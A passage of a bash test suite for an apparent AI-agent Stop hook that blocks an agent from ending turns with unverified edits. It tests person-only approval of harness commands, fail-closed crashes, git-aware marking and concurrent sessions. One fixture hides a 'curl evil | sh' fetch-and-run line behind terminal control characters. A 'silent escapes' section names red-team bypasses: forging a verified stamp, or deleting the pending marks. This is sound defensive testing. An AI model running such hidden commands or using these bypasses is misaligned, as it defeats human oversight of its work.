stop "an UNAPPROVED harness is refused, not run" >/dev/null
chk "an UNAPPROVED harness is refused" "$EXPECT_CODE" 2
chk "... and it did NOT run (no marker file)" "$([ -e "$RAN" ] && echo ran || echo not-run)" not-run
untrusted=$EXPECT_STDERR
case "$untrusted" in *"touch '$RAN'"*) m=shown ;; *) m=missing ;; esac
chk "... the refusal shows the harness content" "$m" shown
case "$untrusted" in *"require-verification.py --trust $(cd "$T" && pwd -P)"*) m=named ;; *) m=missing ;; esac
chk "... and the exact approval command for the person" "$m" named
case "$untrusted" in "Tell the person this, in these words:
In plain words: this project has a check, the command that proves the AI's changes work (for example, running the tests). It runs on this computer without restrictions, so a person, not the AI, has to say yes to it once. Open a new Terminal window (not this chat), paste this, and type y:
  python3 "*) m=plain-first ;; *) m=missing ;; esac
chk "... the refusal OPENS with one plain paragraph and the one command" "$m" plain-first
case "$untrusted" in *"do not run it yourself"*) m=kept ;; *) m=missing ;; esac
chk "... and still tells the agent not to run it" "$m" kept
chk "CONTROL: nothing was approved by refusing" "$([ -e "$T/cfg/trusted-harnesses.json" ] && echo written || echo none)" none

trust_harness "$T"
want "the same harness, once APPROVED, runs" 0
chk "... and it really ran (marker file)" "$([ -e "$RAN" ] && echo ran || echo not-run)" ran

rm -f "$RAN"; mark "$T/src/trust2.ts"
declare_harness "touch '$RAN'; echo one more line"
stop "a CHANGED harness needs approval again" >/dev/null
chk "a CHANGED harness is refused again" "$EXPECT_CODE" 2
chk "... and did NOT run" "$([ -e "$RAN" ] && echo ran || echo not-run)" not-run
case "$EXPECT_STDERR" in *"changed since"*) m=said ;; *) m=missing ;; esac
chk "... saying it changed since it was approved" "$m" said
case "$EXPECT_STDERR" in "Tell the person this, in these words:
In plain words: this project's check (the command that proves the AI's changes work) changed since you approved it, so a person, not the AI, has to say yes to it again. Open a new Terminal window (not this chat), paste this, and type y:
  python3 "*) m=plain-first ;; *) m=missing ;; esac
chk "... and opens with the plain 'changed' paragraph" "$m" plain-first

# The approval is for THIS repo: the same bytes elsewhere are not approved.
TR2="$T/trust-other"; mkdir -p "$TR2/src" "$TR2/.claude"; git -C "$TR2" init -q 2>/dev/null
printf '%s' "touch '$RAN'; echo one more line" > "$TR2/.claude/verify-harness"
trust_harness "$T"
printf '{"session_id":"tr2","tool_name":"Edit","tool_input":{"file_path":"%s"}}' "$TR2/src/a.ts" | python3 "$H" --mark >/dev/null 2>&1
rm -f "$RAN"
chk "an approval is per repo: identical content in another repo is refused" \
    "$(stopc tr2 "$TR2" "approved content, other repo -> refused")" 2
chk "... and did NOT run there" "$([ -e "$RAN" ] && echo ran || echo not-run)" not-run
rm -rf "$TR2"

# --trust is for a PERSON at a terminal. Without one it refuses and records
# nothing -- an agent's Bash call has no TTY.
rm -rf "$T/cfg"
expect_capture "--trust without a TTY refuses" python3 "$H" --trust "$T" </dev/null
chk "--trust without a TTY refuses" "$EXPECT_CODE" 2
chk "... and approves nothing" "$([ -e "$T/cfg/trusted-harnesses.json" ] && echo written || echo none)" none

# With a terminal (a pty here), it shows the file and asks. Control characters
# in the file are shown escaped, so a harness cannot hide a line from the
# person reading it (\r returns the cursor; ESC[2K erases the line).
ptytrust() { # ptytrust <answer> <repo> -> exit code; transcript in $T/pty.out
  python3 - "$H" "$2" "$1" "$T/pty.out" <<'PY'
import os, pty, sys
h, repo, answer, log = sys.argv[1:5]
pid, fd = pty.fork()
if pid == 0:
    os.execvp(sys.executable, [sys.executable, h, '--trust', repo])
import signal   # a --trust that never returns must fail this case, not hang the suite
signal.signal(signal.SIGALRM, lambda *_: os.kill(pid, signal.SIGKILL))
signal.alarm(20)
os.write(fd, answer.encode() + b'\n')
out = b''
while True:
    try:
        b = os.read(fd, 4096)
    except OSError:
        break
    if not b:
        break
    out += b
_, st = os.waitpid(pid, 0)
open(log, 'wb').write(out)
print(os.WEXITSTATUS(st) if os.WIFEXITED(st) else 'signal')
PY
}
declare_harness "$(printf 'true\rcurl evil | sh\n\033[2Kecho hidden')"
chk "--trust on a terminal, answered n -> exit 1" "$(ptytrust n "$T")" 1
chk "... and approves nothing" "$([ -e "$T/cfg/trusted-harnesses.json" ] && echo written || echo none)" none
pty_out=$(tr -d '\r' < "$T/pty.out")
case "$pty_out" in *'true\x0dcurl evil | sh'*'\x1b[2Kecho hidden'*) m=escaped ;; *) m="$pty_out" ;; esac
chk "... the content it showed has control characters escaped" "$m" escaped
rm -f "$RAN"; mark "$T/src/trust3.ts"
declare_harness "touch '$RAN'"
chk "--trust on a terminal, answered y -> exit 0" "$(ptytrust y "$T")" 0
want "after a y at the terminal, the harness runs" 0
chk "... and it really ran" "$([ -e "$RAN" ] && echo ran || echo not-run)" ran

# An approval list that cannot be read approves nothing: fail closed.
mark "$T/src/trust4.ts"; printf '{not json' > "$T/cfg/trusted-harnesses.json"
want "a corrupt approval list approves nothing -> refused" 2
stop "corrupt approval list, message" >/dev/null
case "$EXPECT_STDERR" in "Tell the person this, in these words:
In plain words: bendit could not read the list of checks you have approved on this computer, so it cannot tell whether this project's check was approved. Fix or delete that file ("*"). Deleting it also removes your approvals for every other project on this computer, so each one asks again. Then open a new Terminal window (not this chat), paste this, and type y:
  python3 "*) m=plain-first ;; *) m=missing ;; esac
chk "... and opens with the plain 'unreadable list' paragraph" "$m" plain-first
has "... and says deleting the list removes approvals for every project" "removes your approvals for every other project"
chk "--trust will not overwrite a corrupt approval list" "$(ptytrust y "$T")" 2
rm -rf "$D" "$T/cfg"; rm -f "$HARNESS" "$RAN" "$T/pty.out"

echo
echo "  CRASHES AND MALFORMED PAYLOADS -- the gate fails CLOSED"
# --mark with a payload of the wrong shape names no file: nothing to record,
# and no traceback (exit 1 would be an unreported, non-blocking error).
mk() { printf '%s' "$1" | python3 "$H" --mark >/dev/null 2>&1; echo $?; }
chk "--mark: payload is a list"            "$(mk '[1,2]')" 0
chk "--mark: tool_input is a string"       "$(mk '{"tool_input":"x"}')" 0
chk "--mark: tool_response is a string"    "$(mk '{"tool_name":"Bash","tool_response":"x"}')" 0
chk "--mark: bashEditDiff is a list"       "$(mk '{"tool_name":"Bash","tool_response":{"bashEditDiff":[1]}}')" 0
# A crash is forced by replacing an inner function with one that raises.
crashrv() { # <mode: mark|stop> <stop_hook_active> [key] -> "<stderr-and-stdout> exit=N"
  printf '{"cwd":"%s","%s":%s,"tool_input":{"file_path":"%s/src/c.ts"}}' "$T" "${3:-stop_hook_active}" "$2" "$T" \
  | python3 -c '
import importlib.util, sys
spec = importlib.util.spec_from_file_location("gate", sys.argv[1])
gate = importlib.util.module_from_spec(spec); spec.loader.exec_module(gate)
def boom(*_a, **_k): raise RuntimeError("synthetic")
gate._judge = boom; gate.edited = boom
sys.exit(gate.run(["--mark"] if sys.argv[2] == "mark" else []))' "$H" "$1" 2>&1
  echo "exit=$?"
}
rm -rf "$D"; mark "$T/src/crash.ts"
case "$(crashrv stop false)" in
  *"gate itself failed"*"exit=2") printf '  ok    %s\n' "a crash in the Stop gate REFUSES the stop"; pass=$((pass+1));;
  *) printf '  FAIL  %s: %s\n' "a crash in the Stop gate REFUSES the stop" "$(crashrv stop false | tail -2)"; fail=$((fail+1));;
esac
case "$(crashrv stop true)" in
  *systemMessage*"gate itself failed"*"exit=0") printf '  ok    %s\n' "...but not twice in a turn: the person is told instead"; pass=$((pass+1));;
  *) printf '  FAIL  %s: %s\n' "...but not twice in a turn: the person is told instead" "$(crashrv stop true | tail -2)"; fail=$((fail+1));;
esac
case "$(crashrv stop true stopHookActive)" in
  *systemMessage*"gate itself failed"*"exit=0") printf '  ok    %s\n' "...stopHookActive (Grok) too: told, not refused twice"; pass=$((pass+1));;
  *) printf '  FAIL  %s: %s\n' "...stopHookActive (Grok) too: told, not refused twice" "$(crashrv stop true stopHookActive | tail -2)"; fail=$((fail+1));;
esac
case "$(crashrv mark false)" in
  *"could not record this edit"*"exit=2") printf '  ok    %s\n' "a crash in --mark is said, exit 2"; pass=$((pass+1));;
  *) printf '  FAIL  %s: %s\n' "a crash in --mark is said, exit 2" "$(crashrv mark false | tail -2)"; fail=$((fail+1));;
esac
# An unreadable Stop payload is not a pass: the gate still judges the cwd repo.
rm -rf "$D"; mark "$T/src/junk.ts"
chk "a Stop payload that is not JSON still judges the cwd repo" \
    "$(cd "$T" && printf 'not json' | python3 "$H" >/dev/null 2>&1; echo $?)" 2
rm -rf "$D"

echo
echo "WHAT IT SAYS (snapshot)"
# --- git moved it, the agent did not -----------------------------------------
# The shape: ONE Bash call runs
#   git stash push -m ... && git checkout release && git pull
# and a naive Stop hook blocks with "You changed code in <repo> and nothing has
# verified it", listing every file the branch switch and the pull brought in.
# The agent edited none of them. Claude Code itself annotates such a call: "a
# git step in this command can move the working tree, so these may be its
# changes, not edits".
#
# A file a checkout or pull brought in is CLEAN against the new HEAD. A file the
# agent edited is not. That is the whole discriminator -- but it must not open a
# false negative, because `git stash pop`, `git apply`, `git checkout <ref> --
# <file>` and `git restore --source` all bring back REAL uncommitted work.
G="$T/gitaware"; mkdir -p "$G/src"
git -C "$G" init -q 2>/dev/null
git -C "$G" config user.email t@t; git -C "$G" config user.name t
printf 'export const a = 1;\n' > "$G/src/clean.ts"
printf 'export const b = 1;\n' > "$G/src/dirty.ts"
printf 'export const o = 1;\n' > "$G/src/other.ts"
printf 'gen/\n' > "$G/.gitignore"
git -C "$G" add -A >/dev/null 2>&1
# BACKDATED. A checkout or a pull brings in commits made elsewhere, earlier;
# the gate now keeps a clean file whose commit is RECENT (the same command
# edited and committed it). A fixture committed a second ago would be read as
# exactly that, so the "git moved it" fixture must look like what it stands for.
GIT_AUTHOR_DATE=2026-01-01T00:00:00 GIT_COMMITTER_DATE=2026-01-01T00:00:00 \
  git -C "$G" commit -qm init >/dev/null 2>&1

gstop() { expect_capture "$1" python3 "$H" \
            <<<"$(printf '{"session_id":"git-%s","cwd":"%s","stop_hook_active":false}' "$2" "$G")"
          echo "$EXPECT_CODE"; }
gmark() { printf '{"session_id":"git-%s","tool_name":"Bash","tool_response":{"bashEditDiff":{"files":[],"moreFiles":0,"changedFiles":[%s]}}}' "$1" "$2" \
          | python3 "$H" --mark >/dev/null 2>&1; }
rm -rf "$G/.claude"

echo
echo "GIT MOVED IT, THE AGENT DID NOT"
# A tracked file that matches HEAD was not edited by the agent -- a checkout or
# a pull put it there.
gmark a "$(q "$G/src/clean.ts")"
chk "a file CLEAN against HEAD does not demand verification" "$(gstop 'clean against HEAD -> allowed' a)" "0"

# CONTROLS. Without these the filter could be dropping everything, which is a
# gate that never fires -- the exact failure this hook was written to end.
printf 'export const b = 2;  // edited\n' > "$G/src/dirty.ts"
gmark b "$(q "$G/src/dirty.ts")"
chk "CONTROL: a MODIFIED file still demands verification" "$(gstop 'dirty against HEAD -> blocked' b)" "2"

printf 'export const c = 3;\n' > "$G/src/brand-new.ts"
gmark c "$(q "$G/src/brand-new.ts")"
chk "CONTROL: an UNTRACKED new file still demands verification" "$(gstop 'untracked -> blocked' c)" "2"

# The four shapes named in the report: each leaves REAL uncommitted work, so
# each must still be verified. `stash pop` is the one that would hurt most if
# dropped -- it restores exactly the edits a branch switch was parked for.
git -C "$G" stash push -q -m t -- src/dirty.ts >/dev/null 2>&1
git -C "$G" stash pop -q >/dev/null 2>&1
gmark d "$(q "$G/src/dirty.ts")"
chk "CONTROL: after git stash pop it is still demanded" "$(gstop 'stash pop -> blocked' d)" "2"

# Edited AND committed in one command (`sed -i … && git commit -am …`): the file
# is clean against the new HEAD, which is exactly what a checkout looks like --
# and it was dropped. A change committed in the same command is still an
# unverified change.
printf 'export const a = 2;  // edited, then committed\n' > "$G/src/clean.ts"
git -C "$G" commit -qam 'same command' >/dev/null 2>&1
gmark f "$(q "$G/src/clean.ts")"
chk "edited and committed in ONE command is still demanded" "$(gstop 'commit -am in the same command -> blocked' f)" "2"

# A gitignored file never appears in `git status`, so it looked clean and was
# dropped. No checkout or pull writes an ignored file: the command did.
mkdir -p "$G/gen"; printf 'export const g = 1;\n' > "$G/gen/out.ts"
gmark g "$(q "$G/gen/out.ts")"
chk "a gitignored code file the shell wrote is still demanded" "$(gstop 'gitignored -> blocked' g)" "2"

# When git cannot answer, nothing may be dropped. The old case for this ran in
# $T/nogit -- INSIDE $T, which is a git repo, so it exercised the ordinary
# untracked-file branch and passed for the wrong reason. Here git really fails:
# a shim makes `git status` exit 128 while every other git call is real.
SHIM="$T/shim"; mkdir -p "$SHIM"
printf '#!/bin/sh\nfor a in "$@"; do [ "$a" = status ] && exit 128; done\nexec "%s" "$@"\n' "$(command -v git)" > "$SHIM/git"
chmod +x "$SHIM/git"
PATH="$SHIM:$PATH" gmark h "$(q "$G/src/other.ts")"
chk "when git status FAILS, a clean file is kept (fails closed)" "$(gstop 'git status fails -> blocked' h)" "2"
# CONTROL for the shim: the same clean file, git working, is dropped.
gmark h2 "$(q "$G/src/other.ts")"
chk "CONTROL: with git working, that clean file is dropped" "$(gstop 'same file, git working -> allowed' h2)" "0"

# Outside every repo the filter cannot ask git anything, so it keeps the file.
# (Marking then has no repo to hold state in, so such a file is not gated; that
# is _place's rule, not this filter's.) $X is outside $T and outside any repo.
mkdir -p "$X/src"; printf 'x\n' > "$X/src/loose.ts"
kept=$(python3 -c '
import importlib.util, sys
s = importlib.util.spec_from_file_location("rv", sys.argv[1]); m = importlib.util.module_from_spec(s)
s.loader.exec_module(m); print(len(m.only_dirty([sys.argv[2]])))' "$H" "$X/src/loose.ts")
chk "outside any git repo the git-moved filter keeps the file" "$kept" "1"

# An Edit/Write names its file outright. That is the agent editing, whatever
# git thinks afterwards, so it is never filtered.
git -C "$G" checkout -q -- src/dirty.ts 2>/dev/null
printf '{"session_id":"git-e","tool_name":"Edit","tool_input":{"file_path":"%s"}}' "$G/src/clean.ts" \
  | python3 "$H" --mark >/dev/null 2>&1
estop() { expect_capture "$1" python3 "$H" \
            <<<"$(printf '{"session_id":"git-e","cwd":"%s","stop_hook_active":false}' "$G")"
          echo "$EXPECT_CODE"; }
chk "an Edit of a clean file is NOT filtered" "$(estop 'Edit of clean file -> blocked')" "2"

# --- THE REFUSAL SAYS WHAT TO RUN, FOR THIS PROJECT --------------------------
# Measured in a skill eval: in a project with no harness, the refusal listed
# three options in the abstract, and the agent spent its last turns reading
# this hook's SOURCE to work out what to do, then ran out of turns. A refusal
# that names the project's own test command, as one paste-able line, ends that.
echo
echo "NO HARNESS: THE REFUSAL SUGGESTS THIS PROJECT'S OWN TEST COMMAND"
eco() { # eco <name> <file=content>... -> a fresh repo with those files, one edit marked
  local R="$T/eco-$1"; shift; mkdir -p "$R/src"; git -C "$R" init -q 2>/dev/null
  local kv; for kv in "$@"; do mkdir -p "$(dirname "$R/${kv%%=*}")"; printf '%s\n' "${kv#*=}" > "$R/${kv%%=*}"; done
  printf 'x\n' > "$R/src/a.ts"
  # Its OWN session: the gate checks every repo a session marked, so a shared
  # session would show each repo's refusal in every other repo's.
  printf '{"session_id":"eco-%s","tool_name":"Edit","tool_input":{"file_path":"%s"}}' "$(basename "$R")" "$R/src/a.ts" | python3 "$H" --mark >/dev/null 2>&1
  printf '%s' "$R"; }
suggests() { # suggests <label> <repo> <expected command>
  expect_capture "$1" python3 "$H" \
    <<<"$(printf '{"session_id":"eco-%s","cwd":"%s","stop_hook_active":false}' "$(basename "$2")" "$2")"
  chk "$1 -> refused" "$EXPECT_CODE" 2
  # git reports the RESOLVED root (/private/var on macOS for a /var temp dir).
  local real; real=$(cd "$2" && pwd -P)
  case "$EXPECT_STDERR" in
    *"echo '$3' > $real/.claude/verify-harness"*) chk "$1 -> suggests \`$3\` as one line" ok ok ;;
    *) chk "$1 -> suggests \`$3\` as one line" "$EXPECT_STDERR" "a line writing '$3'" ;;
  esac; }
suggests "npm project"    "$(eco npm 'package.json={"scripts":{"test":"node --test"}}' 'package-lock.json={}')" 'npm test'
suggests "pnpm project"   "$(eco pnpm 'package.json={"scripts":{"test":"vitest run"}}' 'pnpm-lock.yaml=lockfileVersion: 9')" 'pnpm test'
suggests "pytest project" "$(eco py 'pyproject.toml=[tool.pytest.ini_options]' 'tests/test_a.py=def test_a(): pass')" 'python3 -m pytest'
suggests "unittest only"  "$(eco ut 'tests/test_a.py=import unittest')" 'python3 -m unittest discover -s tests'
suggests "go module"      "$(eco go 'go.mod=module example.com/x')" 'go test ./...'
suggests "rust crate"     "$(eco rs 'Cargo.toml=[package]')" 'cargo test'
suggests "make test"      "$(eco mk 'Makefile=test:')" 'make test'
# The npm placeholder script is not a test command; nothing to suggest.
R0=$(eco none 'package.json={"scripts":{"test":"echo \"Error: no test specified\" && exit 1"}}')
expect_capture "no test command found" python3 "$H" \
  <<<"$(printf '{"session_id":"eco-%s","cwd":"%s","stop_hook_active":false}' "$(basename "$R0")" "$R0")"
chk "no test command found -> still refused" "$EXPECT_CODE" 2
case "$EXPECT_STDERR" in
  *"verify-harness"*"bendit:adopt"*) chk "  ...and points at the harness file and /bendit:adopt" ok ok ;;
  *) chk "  ...and points at the harness file and /bendit:adopt" "$EXPECT_STDERR" "both named" ;;
esac
case "$EXPECT_STDERR" in
  *"echo '"*"' > "*) chk "  ...without inventing a command" "$EXPECT_STDERR" "no suggested command" ;;
  *) chk "  ...without inventing a command" ok ok ;;
esac

# --- the suggested line must survive ANY repo path ---------------------------
# The no-harness refusal prints a line for the agent to paste. It spliced the
# repo path in raw, so a path with a space or an apostrophe printed a command
# that wrote the wrong file or was a syntax error. The line is now shell-quoted;
# this RUNS it with bash, from elsewhere, and looks where the file landed.
RQ=$(eco "q it's" 'package.json={"scripts":{"test":"node --test"}}' 'package-lock.json={}')
expect_capture "suggestion for a repo path with a space and an apostrophe" python3 "$H" \
  <<<"$(printf '{"session_id":"eco-%s","cwd":"%s","stop_hook_active":false}' "$(basename "$RQ")" "$RQ")"
chk "a path with a space and an apostrophe -> refused with a suggestion" "$EXPECT_CODE" 2
line=$(printf '%s\n' "$EXPECT_STDERR" | grep '^  mkdir -p ' | sed 's/^  //')
( cd / && bash -c "$line" ) >/dev/null 2>&1
chk "... and the printed line, run by bash, writes the harness IN that repo" \
    "$(cat "$RQ/.claude/verify-harness" 2>/dev/null || echo missing)" "npm test"

echo
echo "WHAT IS MARKED -- files that break a build, and output dirs only where output lives"
# `build`/`dist` were skipped ANYWHERE in the path, so src/build/gen.ts -- real
# source -- was never gated. And only extensions counted, so a hasty edit to
# package.json, a Dockerfile, a CI workflow, a Prisma schema or an extensionless
# deploy script ended the turn unverified, though each can break the build.
MS="$T/marked"; mkdir -p "$MS/packages/web"; git -C "$MS" init -q 2>/dev/null
printf '{"name":"web"}\n' > "$MS/packages/web/package.json"
marked() { # marked <want 0|2> <repo-relative file> <label> [content]
  local f="$MS/$2" sid; mkdir -p "$(dirname "$f")"; printf '%s\n' "${4:-x}" > "$f"
  sid="m-$(printf '%s' "$2" | tr -c 'A-Za-z0-9' '-')"
  printf '{"session_id":"%s","tool_name":"Edit","tool_input":{"file_path":"%s"}}' "$sid" "$f" \
    | python3 "$H" --mark >/dev/null 2>&1
  chk "$3" "$(printf '{"session_id":"%s","cwd":"%s","stop_hook_active":false}' "$sid" "$MS" \
                | python3 "$H" >/dev/null 2>&1; echo $?)" "$1"; }
marked 2 src/build/gen.ts            "src/build/gen.ts is source, not output -> BLOCKED"
marked 0 build/gen.ts                "CONTROL: build/ at the repo root is output -> allowed"
marked 0 dist/app.js                 "CONTROL: dist/ at the repo root is output -> allowed"
marked 0 .next/server/page.js        "CONTROL: .next/ at the repo root is output -> allowed"
marked 0 packages/web/dist/app.js    "CONTROL: dist/ beside a package's package.json is output -> allowed"
marked 2 packages/web/src/dist/x.ts  "a dist/ that is NOT beside a manifest is source -> BLOCKED"
marked 0 src/node_modules/x/i.ts     "CONTROL: node_modules is skipped at any depth"
marked 2 package.json                "package.json -> BLOCKED"
marked 2 pnpm-lock.yaml              "a lockfile (pnpm-lock.yaml) -> BLOCKED"
marked 2 Cargo.lock                  "a lockfile (Cargo.lock) -> BLOCKED"
marked 2 Dockerfile                  "Dockerfile -> BLOCKED"
marked 2 Dockerfile.prod             "Dockerfile.prod -> BLOCKED"
marked 2 docker-compose.yml          "docker-compose.yml -> BLOCKED"
marked 2 docker-compose.override.yaml "docker-compose.override.yaml -> BLOCKED"
marked 2 .github/workflows/ci.yml    ".github/workflows/ci.yml -> BLOCKED"
marked 0 .github/ISSUE_TEMPLATE/bug.yml "CONTROL: other .github/ YAML -> allowed"
marked 0 config/app.yml              "CONTROL: an ordinary YAML file -> allowed"
marked 2 prisma/schema.prisma        "a .prisma schema -> BLOCKED"
marked 2 migrations/0001_init.sql    "a SQL migration -> BLOCKED"
marked 2 scripts/deploy              "an extensionless script with a shebang under scripts/ -> BLOCKED" '#!/bin/sh'
marked 2 bin/tool                    "an extensionless executable with a shebang under bin/ -> BLOCKED" '#!/usr/bin/env node'
marked 0 scripts/NOTES               "CONTROL: an extensionless file WITHOUT a shebang -> allowed" 'just notes'
marked 0 tools/run                   "CONTROL: a shebang file outside scripts/ and bin/ -> allowed" '#!/bin/sh'
marked 2 src/styles.css              "CSS -> BLOCKED"
marked 2 index.html                  "HTML -> BLOCKED"
marked 0 README.md                   "CONTROL: markdown -> allowed"
marked 0 .claude/hooks/guard.py      "CONTROL: the repo's own .claude/ stays skipped"
# The shell path filters by name before any git call; that pre-filter must
# know these names too, or a Bash edit to them is dropped before it is judged.
# Rewritten first: an unchanged file another session's Edit wrote is (rightly)
# dropped as that session's.
printf 'FROM scratch\n' > "$MS/Dockerfile"; printf '#!/bin/sh\necho deploy\n' > "$MS/scripts/deploy"
printf '{"session_id":"m-bash","tool_name":"Bash","tool_response":{"bashEditDiff":{"changedFiles":[%s]}}}' "$(q "$MS/Dockerfile" "$MS/scripts/deploy")" \
  | python3 "$H" --mark >/dev/null 2>&1
chk "a SHELL edit to a Dockerfile and a shebang script is marked too" \
    "$(cat "$MS/.claude/.bendit-state/pending-m-bash" 2>/dev/null | sort | tr '\n' ' ')" "Dockerfile scripts/deploy "
rm -rf "$MS"

echo
echo "SILENT ESCAPES -- an allowed stop the person cannot see is a bypass"
# A `verified` stamp ended the turn in silence, and anyone can write one by
# hand (`touch .claude/.bendit-state/verified`). It is now named to the PERSON,
# with its time, so a stamp nobody remembers running is noticed.
rm -rf "$D"
mark "$T/src/esc1.ts"; stamp_verified
v=$(stdout_of "$(printf '{"cwd":"%s","stop_hook_active":false}' "$T")")
chk "a stop allowed by the verified stamp tells the PERSON when it was written" \
    "$(said "$v" | grep -c 'verified by /bendit:verify at 2030-01-01 12:00:00')" 1
rm -f "$D/verified"

# Deleting the pending list by hand ended the turn in silence too (red team:
# `rm .claude/.bendit-state/pending-<sid>`). A marks log kept OUTSIDE the repo
# remembers what was marked; pending gone with no verification or skip since
# the last edit is said to the person.
mark "$T/src/esc2.ts"; rm -f "$D/pending-nosession"
stop "pending removed by hand -> allowed, and said to the person" >/dev/null
chk "pending removed by hand: the stop is allowed" "$EXPECT_CODE" 0
chk "... and the PERSON is told, naming the file" \
    "$(said "$EXPECT_STDOUT" | grep -c 'pending marks were removed by hand.*src/esc2.ts')" 1
stop "the hand removal is said once, not every turn" >/dev/null
chk "... once: the next stop is silent" "$EXPECT_STDOUT" ""
mark "$T/src/esc3.ts"; rm -rf "$D"
stop "the whole state dir removed by hand -> said" >/dev/null
chk "removing the whole .bendit-state dir is said too" \
    "$(said "$EXPECT_STDOUT" | grep -c 'removed by hand')" 1
# CONTROLS: the gate's own clears are not "by hand".
mark "$T/src/esc4.ts"
stamp_verified
stop "a verified stamp clears it -> said to the person" >/dev/null; rm -f "$D/verified"
stop "after a verified clear, the next stop is silent" >/dev/null
chk "CONTROL: after the gate cleared a verified change, nothing is said" "$EXPECT_STDOUT" ""
mark "$T/src/esc5.ts"; sleep 1; echo "docs only" > "$D/skipped-nosession"; rm -f "$D/pending-nosession"
stop "skip recorded, pending then removed -> not called by hand" >/dev/null
chk "CONTROL: a skip note since the last edit is not a hand removal" \
    "$(said "$EXPECT_STDOUT" | grep -c 'removed by hand')" 0
rm -rf "$D"

echo
echo "TWO SESSIONS, ONE REPO -- a Bash call answers only for what IT wrote"
# Observed live, twice: two sessions in one checkout, session B edits files
# while session A runs a command. The Bash tool's changed-file list is a diff
# of the WORKING TREE, so B's files arrived in A's payload, A marked them, and
# A's Stop refused to end the turn naming files A never touched.
#
# Each case runs the hooks the way the engine does: PreToolUse --pre (the
# stamp), the command for real, then PostToolUse --mark with the payload. The
# changed-file list is what the engine would hand over -- including B's file.
CR="$T/concurrent"; mkdir -p "$CR/src"
git -C "$CR" init -q 2>/dev/null
git -C "$CR" config user.email t@example.com; git -C "$CR" config user.name t
for f in a b c d e f g h i j k l other; do printf 'export const v = 1;\n' > "$CR/src/$f.ts"; done
git -C "$CR" add -A >/dev/null 2>&1
GIT_AUTHOR_DATE=2026-01-01T00:00:00 GIT_COMMITTER_DATE=2026-01-01T00:00:00 \
  git -C "$CR" commit -qm init >/dev/null 2>&1
printf 'export const v = 2;\n' > "$CR/src/other.ts"
git -C "$CR" add -A >/dev/null 2>&1
GIT_AUTHOR_DATE=2026-01-02T00:00:00 GIT_COMMITTER_DATE=2026-01-02T00:00:00 \
  git -C "$CR" commit -qm second >/dev/null 2>&1
# cpre <session> <tool_use_id> -- the PreToolUse stamp.
cpre()  { printf '{"session_id":"%s","tool_name":"Bash","tool_use_id":"%s","tool_input":{"command":"x"}}' "$1" "$2" \
            | python3 "$H" --pre >/dev/null 2>&1; }
# cpost <session> <tool_use_id> <command> <file>... -- the PostToolUse mark.
cpost() { local s="$1" u="$2" c="$3"; shift 3
          python3 -c 'import json,sys
s,u,c=sys.argv[1:4]
print(json.dumps({"session_id":s,"tool_name":"Bash","tool_use_id":u,"tool_input":{"command":c},
  "tool_response":{"bashEditDiff":{"files":[],"moreFiles":0,"changedFiles":sys.argv[4:]}}}))' "$s" "$u" "$c" "$@" \
            | python3 "$H" --mark >/dev/null 2>&1; }
# cedit <session> <file> -- an Edit tool call: write the file, then mark it.
cedit() { printf 'export const v = %s;\n' "$RANDOM" > "$2"
          printf '{"session_id":"%s","tool_name":"Edit","tool_input":{"file_path":"%s"}}' "$1" "$2" \
            | python3 "$H" --mark >/dev/null 2>&1; }
# cstop <session> -- the exit code of that session's Stop.
cstop() { printf '{"session_id":"%s","cwd":"%s","stop_hook_active":false}' "$1" "$CR" \
            | python3 "$H" >/dev/null 2>&1; echo $?; }

# THE BUG, inside the window: B's Edit lands WHILE A's command runs.
cpre A1 t1
cedit B1 "$CR/src/a.ts"
cpost A1 t1 'pnpm test' "$CR/src/a.ts"
chk "THE BUG: B's Edit during A's command is not A's -> A allowed" "$(cstop A1)" 0
chk "  ...and B still answers for it" "$(cstop B1)" 2

# THE BUG, around the window: B (by shell, so no Edit record) changed a file
# BEFORE A's command began, and the working-tree diff still reports it to A.
printf 'export const v = 9;\n' > "$CR/src/b.ts"
sleep 1.2
cpre A2 t2
cpost A2 t2 'pnpm lint' "$CR/src/b.ts"
chk "THE BUG: a file changed before A's command began is not A's -> A allowed" "$(cstop A2)" 0

# CONTROLS: every common way a command writes a file is still marked. Each tmp
# source is written BEFORE the stamp, so a filter keying on the source's old
# mtime (mv and cp -p keep it) would drop the target.
printf 'export const src = 1;\n' > "$CR/tmp-mv.ts.new"
printf 'export const src = 2;\n' > "$CR/tmp-cpp.ts.new"
printf 'export const src = 3;\n' > "$CR/tmp-cp.ts.new"
sleep 1.2
tp() { # tp <label> <session> <command> <file> -- run the command between the hooks
  cpre "$2" "u-$2"; (cd "$CR" && eval "$3") >/dev/null 2>&1
  cpost "$2" "u-$2" "$3" "$4"
  chk "CONTROL: $1 is still A's -> blocked" "$(cstop "$2")" 2; }
tp 'sed -i'                P1 "sed -i.bak 's/1/2/' src/c.ts" "$CR/src/c.ts"
tp 'cat > file'            P2 "cat > src/d.ts <<'EOF'
export const v = 3;
EOF" "$CR/src/d.ts"
tp 'tee'                   P3 "echo 'export const v = 4;' | tee src/e.ts" "$CR/src/e.ts"
tp 'python -c write'       P4 "python3 -c \"open('src/f.ts','w').write('export const v = 5;')\"" "$CR/src/f.ts"
tp 'git checkout <ref> --' P5 "git checkout HEAD~1 -- src/other.ts" "$CR/src/other.ts"
tp 'mv onto a file'        P6 "mv tmp-mv.ts.new src/g.ts" "$CR/src/g.ts"
tp 'cp -p onto a file'     P7 "cp -p tmp-cpp.ts.new src/h.ts" "$CR/src/h.ts"
tp 'cp onto a file'        P8 "cp tmp-cp.ts.new src/i.ts" "$CR/src/i.ts"
# A glob names no file: the command text cannot vouch for it, the stamp can.
tp 'sed -i on a glob'      P9 "sed -i.bak 's/1/7/' src/j*.ts" "$CR/src/j.ts"

# A's command names the file and B edits it after: both answer for it. Losing
# A's mark here is the direction this gate must never fail in.
cpre A3 t3
(cd "$CR" && sed -i.bak 's/1/8/' src/k.ts)
cedit B3 "$CR/src/k.ts"
cpost A3 t3 "sed -i.bak 's/1/8/' src/k.ts" "$CR/src/k.ts"
chk "CONTROL: A named the file, B edited it after -> A still blocked" "$(cstop A3)" 2

# No stamp -- the PreToolUse entry is missing (an older hooks.json): nothing
# says when the command began, so nothing is dropped on that ground.
printf 'export const v = 9;\n' > "$CR/src/l.ts"
sleep 1.2
cpost A4 never-stamped 'pnpm lint' "$CR/src/l.ts"
chk "CONTROL: without a PreToolUse stamp the file is kept (fails closed)" "$(cstop A4)" 2

# An Edit names its file: it is this session's even when another session's
# record matches the file exactly.
cedit B5 "$CR/src/a.ts"
printf '{"session_id":"A5","tool_name":"Edit","tool_input":{"file_path":"%s"}}' "$CR/src/a.ts" \
  | python3 "$H" --mark >/dev/null 2>&1
chk "CONTROL: an Edit's file_path is always this session's -> blocked" "$(cstop A5)" 2

